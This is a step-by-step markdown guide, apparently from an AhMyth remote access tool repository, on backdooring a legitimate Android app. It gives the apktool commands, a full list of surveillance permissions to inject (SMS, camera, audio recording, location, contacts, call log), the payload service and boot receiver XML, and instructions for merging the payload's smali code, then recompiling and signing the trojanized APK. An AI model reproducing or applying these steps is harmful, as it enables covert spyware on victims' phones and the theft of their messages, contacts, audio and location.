## <div align="center">Prerequisites</div>
- [Apktool](https://GitHub.com/iBotPeaches/apktool)
- A properly configured, decompiled AhMyth payload
- Patience

<br></br>
## <div align="center">Boot Method</div>
01. Decompile the original application using *Apktool*.
```
apktool d original.apk
```
```
java -jar apktool.jar d original.apk
```
<br></br>

#
02. Enter the decompiled application folder and open the *AndroidManifest.xml* file in an editor such as *Visual Studio Code* or *Sublime*.
<br></br>

#
03. Copy the payload permissions from the *"Payload Permissions"* dropdown tab below, and inject them with the applications existing permissions, then save the file. Follow the dropdown *"Help"* tab to view an example if you get stuck.
<details>
  <summary>Payload Permissions</summary>

```xml
<uses-permission android:name="android.permission.WAKE_LOCK"/>
<uses-permission android:name="android.permission.CAMERA"/>
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_SETTINGS"/>
<uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS"/>
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
<uses-permission android:name="android.permission.READ_SMS"/>
<uses-permission android:name="android.permission.SEND_SMS"/>
<uses-permission android:name="android.permission.RECEIVE_SMS"/>
<uses-permission android:name="android.permission.WRITE_SMS"/>
<uses-feature android:name="android.hardware.camera"/>
<uses-feature android:name="android.hardware.camera.autofocus"/>
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
<uses-permission android:name="android.permission.READ_PHONE_STATE"/>
<uses-permission android:name="android.permission.READ_CALL_LOG"/>
<uses-permission android:name="android.permission.PROCESS_OUTGOING_CALLS"/>
<uses-permission android:name="android.permission.READ_CONTACTS"/>
<uses-permission android:name="android.permission.RECORD_AUDIO"/>
<uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
<uses-permission android:name="android.permission.INSTALL_PACKAGE"/>
```
</details>

<details>
  <summary>ℹ️ Help</summary>
<br></br>

> Before

[Picture Here]()
<br></br>
#
> After

![Permissions Injection - AFTER](https://github.com/Morsmalleo/AhMyth/assets/64344168/0321071e-6d4f-493e-96b1-33a904be3623)
</details>
<br></br>

#
04. Copy the payload *Service* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<service android:enabled="true" android:exported="false" android:name="ahmyth.mine.king.ahmyth.MainService"/>
```
<details>
  <summary>ℹ️ Help</summary>
<br></br>

If the manifest contains existing services, then insert the payload service below the last service in the manifest like so:
<br></br>

> Before

- [Picture Here]()
<br></br>

> After

- [Picture Here]()
<br></br>
#
If the manifest does not contain any existing services, then insert the payload service just before the closing application tag in the manifest like so:
<br></br>

> Before

- [Picture Here]()
<br></br>

> After

![Service Injection - Application Tag - AFTER png](https://github.com/Morsmalleo/AhMyth/assets/64344168/ca6406db-899b-42e7-892e-cf089aa25236)

</details>
<br></br>

#
05. Copy the payload *Receiver* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<receiver android:enabled="true" android:exported="true" android:name="ahmyth.mine.king.ahmyth.MyReceiver">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```
<details>
  <summary>ℹ️ Help</summary>
<br></br>

If the manifest contains existing receivers, then insert the payload receiver below the last receiver in the manifest like so:
<br></br>

> Before

- [Picture Here]()
<br></br>

> After

- [Picture Here]()
<br></br>
#
If the manifest does not contain any existing receivers, then insert the payload receiver just before the closing application tag in the manifest like so:
<br></br>

> Before

- [Picture Here]()
<br></br>

> After

![Receiver Injection - Application Tag - AFTER](https://github.com/Morsmalleo/AhMyth/assets/64344168/13cf3efe-e6db-4e59-bc1c-33c76786ee27)

<br></br>
</details>

#
06. Head into the Decompiled APK folder of your AhMyth Payload and enter the `smali` directory.
<br></br>

#
07. Copy the payload folders inside the `smali` directory, excluding the `android` and `androidx` folders.
<br></br>

#
08. Head back into the decompiled original application we're backdooring, and create a new *smali_classes(X)* directory (where *X* refers to the directory's respective numbering), click to the dropdown tab below to see more information about creating *smali_classes(X)* directories appropriately.

<details>
  <summary>Creating "smali_classes(X)" Directories Appropriately</summary>
<br></br>

Creating *smali_classes(X)* directories isn't as hard as it sounds.

If the decompiled original application contains only one smali directory, then this directory will always be titled `"smali"`, in which case all we need to do is create a new `"smali_classes2"` directory and paste our copied AhMyth payload folders in the newly created `"smali_classes2"` directory
<br></br>

> Before

<img width="960" alt="smali_classesX - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/9563412e-6902-4e65-b8d5-44013cf80ba8">

<br></br>

> After

![smali_classesX - After png](https://github.com/Morsmalleo/AhMyth/assets/64344168/f2e9ed9c-c673-4a6f-9b65-6a36d66ad3e4)

<br></br>
#
If the decompiled original application contains multiple smali directories, then that means that we have a list of *smali_classes(X)* folders on our hands, you'll notice these directories are numbered as well. 

So in order to create our new payload directory, all we need to do is following the numbering of the directories, which simply means that we create a *smali_classes(X)* folder based on the numbering of the last existing *smali_classes(X)* folder. 

So for example if this last existing *smali_classes(X)* folder is numbered as `smali_classes10`, then we simply create the directory `smali_classes11` and so on, the new directory's numbering should always be 1 more than the last existing *smali_classes(X)* folder.

- Before
- [Picture here]()
<br></br>

- After
- [Picture here]()
<br></br>

</details>
<br></br>

#
09. Paste the copied AhMyth payload folders into the newly created *smali_classesX* directory.
<br></br>

#
10. Close everything, and recompile the backdoored application using *Apktool*.
```
apktool b original -o Ahmyth.apk
```
```
java -jar apktool.jar b original -o Ahmyth.apk
```
<br></br>

#
11. Sign the backdoored application using an APK signer such as [Uber APK Signer](https://GitHub.com/patrickfav/uber-apk-signer)